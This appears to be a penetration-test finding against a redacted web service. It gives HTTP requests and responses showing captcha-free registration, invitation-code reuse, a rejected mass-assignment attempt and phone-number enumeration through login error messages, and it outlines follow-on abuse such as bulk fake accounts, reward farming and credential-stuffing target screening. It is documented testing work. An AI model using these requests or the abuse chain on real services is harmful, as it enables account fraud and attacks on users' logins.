# ── 实测请求 / 响应（2026-11-13 04:42~04:45 UTC，curl，https://<host>） ──

## ① 无验证码 / 无短信校验即可注册（邀请码 <INVITE_CODE> 直接可用）
POST /api/v1/user/userInfo/register/ HTTP/1.1
Host: <host>
Content-Type: application/json

{"phone_number":"<TEST_PHONE_1>","password":"<REDACTED>","invitation_code":"<INVITE_CODE>"}

HTTP/2 201
{"code":0,"msg":"注册成功","data":null}


## ② 同一邀请码复用 + 投越权字段（无速率/次数限制；字段被忽略）
POST /api/v1/user/userInfo/register/ HTTP/1.1
Host: <host>
Content-Type: application/json

{"phone_number":"<TEST_PHONE_2>","password":"<REDACTED>","invitation_code":"<INVITE_CODE>",
 "roles":["管理员"],"is_customer_service_supervisor":true}

HTTP/2 201
{"code":0,"msg":"注册成功","data":null}


## ③ 注册出的账号真实可登录并下发业务 JWT
POST /api/v1/user/login/ HTTP/1.1
Host: <host>
Content-Type: application/json

{"phone_number":"<TEST_PHONE_1>","password":"<REDACTED>"}

HTTP/2 200
{"code":0,"msg":"成功","data":{"refresh":"eyJ...","access":"eyJ..."}}

# access payload（base64 解出）：
# {"token_type":"access","exp":1794717773,"iat":1794544973,"jti":"...","user_id":26510}


## ④ 越权字段确实被忽略（排除 mass assignment 提权误报）
GET /api/v1/user/usersProfile/ HTTP/1.1
Host: <host>
Authorization: Bearer <access>

HTTP/2 200
{"code":0,"msg":"成功","data":{"id":26510,"phone_number":"<TEST_PHONE_1>",
 "roles":[],"is_customer_service_supervisor":false,"balance":"0.000",...}}


## ⑤ 登录回显两态 → 手机号注册状态枚举
POST /api/v1/user/login/ HTTP/1.1
Content-Type: application/json

{"phone_number":"admin","password":"x"}

HTTP/2 400
{"code":-1,"msg":"该手机号未注册","data":null}

# 对照：已注册号 + 错误口令 → {"code":-1,"msg":"密码错误"}
# ⇒ 「未注册」/「密码错误」文案分叉 = 零成本枚举任意手机号是否注册（可用于撞库前的目标筛选）


# ── 影响链 ──
# 批量建号（无验证码）→ 立即得到 JWT 会话 → 形成合法低权身份跳板：
#   · 用于后续越权/IDOR/业务逻辑验证（有身份比匿名命中率高一个量级）；
#   · 用于刷新人奖励 / 试用额度（同站常见组合，需另测）；
#   · 配合 ⑤ 的枚举面，可先筛出真实用户手机号再做定向弱口令点验证（≤50 次/入口）。
# 未取得任何他人数据、未提权（roles 仍为空）→ 定 medium。


# ── 判据与误判排除 ──
# 1) 「注册成功」不等于漏洞：必须证明②同一邀请码可复用（一次性码不算）+ ③账号能登录（不是空壳 201）。
# 2) 投 roles 字段 201 不等于提权：必须回读 profile 确认 roles=[]，否则应改判为 mass assignment（更高危）。
# 3) 「未注册/密码错误」文案相同或统一 400 → 枚举不成立。


# ── 失败常见原因 ──
# 1) 邀请码硬门：缺码/错码 → 400/422，msg 通常直说「邀请码无效」，换码而不是爆破。
# 2) 手机号格式或归属地校验：先拿一个已知可注册的号做阳性基线。
# 3) 服务端已加图形码/短信码 → 注册体会要求 captcha / sms_code 字段，本条随之失效。
# 4) 代理改写响应（走平台 mitm 代理）→ 全阴性假结论，必须 --noproxy '*'。